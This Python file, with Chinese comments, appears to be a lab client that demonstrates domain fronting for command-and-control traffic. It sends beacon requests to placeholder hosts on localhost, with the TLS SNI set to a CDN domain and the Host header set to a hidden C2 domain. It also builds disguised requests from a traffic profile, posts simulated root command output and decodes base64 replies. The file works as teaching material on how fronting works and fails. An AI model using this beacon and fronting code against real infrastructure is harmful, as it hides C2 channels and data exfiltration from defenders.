"""
手动客户端：发一条心跳/请求，打印连接参数与实际响应。

用法（配合 server.py 起好服务）：
    # 1) 正常访问 CDN：SNI 与 Host 相同
    python3.12 beacon.py --sni cdn-front.example --host cdn-front.example --mode raw

    # 2) 域前置：SNI 是 CDN 域名，Host 是 C2 域名
    python3.12 beacon.py --sni cdn-front.example --host c2.hidden.example --mode profile

    # 3) 证伪：SNI 直接用 C2 域名（证书 SAN 不含它，握手阶段失败）
    python3.12 beacon.py --sni c2.hidden.example --host c2.hidden.example --mode profile

    # 4) 直连源站（跳过边缘；用来理解"为什么需要边缘"）
    python3.12 beacon.py --direct --mode raw

参数：
    --mode raw|profile  raw 是裸心跳（/beacon?id=1, python-urllib UA）；
                        profile 按 profiles/web_js.profile 构造伪装请求。
    --method GET|POST   POST 时按 profile 的 http-post.output 生成 body。
    --port / --connect  默认 127.0.0.1:9443；--direct 时默认 9101。
"""

import argparse
import base64
import socket
import ssl
import sys

import profile as prof
import server as srv

PROFILE_FILE = srv.PROFILE_FILE


def _decode_profile_output(text, profile_obj):
    spec = profile_obj.blocks["http-get"].server_spec
    body = text.strip()
    if spec["prepend"]:
        if not body.startswith(spec["prepend"]):
            return ""
        body = body[len(spec["prepend"]):]
    if spec["append"] and body.endswith(spec["append"]):
        body = body[:-len(spec["append"])]
    padded = body + "=" * (-len(body) % 4)
    try:
        return base64.b64decode(padded).decode("utf-8", "replace")
    except Exception:
        return ""


def _build_request(profile_obj, mode, method):
    """按模式与 profile 生成 (path, headers, body_bytes)。"""
    if mode == "profile":
        if method == "POST":
            path, headers, body = profile_obj.build_post_request(b"uid=0(root) gid=0(root)")
            return path, headers, body.encode("ascii")
        path, headers = profile_obj.build_get_request(b"beacon-id-001")
        return path, headers, None
    if method == "POST":
        headers = {"Content-Type": "application/x-www-form-urlencoded"}
        body = b"v=" + base64.urlsafe_b64encode(b"uid=0(root)").rstrip(b"=")
        return "/beacon?id=1", headers, body
    return "/beacon?id=1", {"User-Agent": "python-urllib/3.12"}, None


def _https_request(connect, port, sni, host, path, headers, body, method):
    """真 TLS 握手 + 原始 HTTP/1.1 收发，返回 (status, response_headers, body_text)。"""
    ctx = srv.make_client_context()
    sock = ctx.wrap_socket(
        socket.create_connection((connect, port), timeout=5),
        server_hostname=sni,
    )
    try:
        lines = ["%s %s HTTP/1.1" % (method, path), "Host: %s" % host, "Connection: close"]
        for key, value in headers.items():
            lines.append("%s: %s" % (key, value))
        if body:
            lines.append("Content-Length: %d" % len(body))
        sock.sendall(("\r\n".join(lines) + "\r\n\r\n").encode("latin-1") + (body or b""))
        chunks = []
        while True:
            chunk = sock.recv(4096)
            if not chunk:
                break
            chunks.append(chunk)
    finally:
        sock.close()
    return _parse_response(b"".join(chunks))


def _http_direct_request(connect, port, host, path, headers, body, method):
    """纯 HTTP 直连源站（模拟无 CDN 场景）。"""
    sock = socket.create_connection((connect, port), timeout=5)
    try:
        lines = ["%s %s HTTP/1.1" % (method, path), "Host: %s" % host, "Connection: close"]
        for key, value in headers.items():
            lines.append("%s: %s" % (key, value))
        if body:
            lines.append("Content-Length: %d" % len(body))
        sock.sendall(("\r\n".join(lines) + "\r\n\r\n").encode("latin-1") + (body or b""))
        chunks = []
        while True:
            chunk = sock.recv(4096)
            if not chunk:
                break
            chunks.append(chunk)
    finally:
        sock.close()
    return _parse_response(b"".join(chunks))


def _parse_response(data):
    head, _, payload = data.partition(b"\r\n\r\n")
    head_lines = head.split(b"\r\n")
    status = int(head_lines[0].split()[1])
    headers = {}
    for line in head_lines[1:]:
        if b":" in line:
            k, v = line.split(b":", 1)
            headers[k.decode("latin-1").strip()] = v.decode("latin-1").strip()
    return status, headers, payload.decode("utf-8", "replace")


def main():
    ap = argparse.ArgumentParser(description="手动发一条域前置/心跳请求")
    ap.add_argument("--sni", default=srv.FRONT_DOMAIN)
    ap.add_argument("--host", default=srv.FRONT_DOMAIN)
    ap.add_argument("--mode", choices=["raw", "profile"], default="raw")
    ap.add_argument("--method", choices=["GET", "POST"], default="GET")
    ap.add_argument("--connect", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--direct", action="store_true", help="纯 HTTP 直连 C2 源站（跳过 CDN 边缘）")
    args = ap.parse_args()

    profile_obj = prof.load_profile(PROFILE_FILE)
    path, headers, body = _build_request(profile_obj, args.mode, args.method)
    port = args.port if args.port is not None else (srv.ORIGIN_PORT if args.direct else srv.FRONT_PORT)

    if args.direct:
        print("[beacon] direct http://%s:%d host=%s mode=%s path=%s" % (
            args.connect, port, args.host, args.mode, path))
        status, resp_headers, payload = _http_direct_request(
            args.connect, port, args.host, path, headers, body, args.method)
    else:
        print("[beacon] tls %s:%d sni=%s host=%s mode=%s path=%s" % (
            args.connect, port, args.sni, args.host, args.mode, path))
        try:
            status, resp_headers, payload = _https_request(
                args.connect, port, args.sni, args.host, path, headers, body, args.method)
        except ssl.SSLCertVerificationError as exc:
            print("[beacon] TLS 失败: %s: %s" % (type(exc).__name__, str(exc)[:160]))
            sys.exit(2)

    print("[beacon] HTTP %d" % status)
    for key in ("Content-Type",):
        if key in resp_headers:
            print("[beacon] %s: %s" % (key, resp_headers[key]))
    print("[beacon] body: %s" % payload.strip())
    decoded = _decode_profile_output(payload, profile_obj)
    if decoded:
        print("[beacon] decoded: %s" % decoded)


if __name__ == "__main__":
    main()
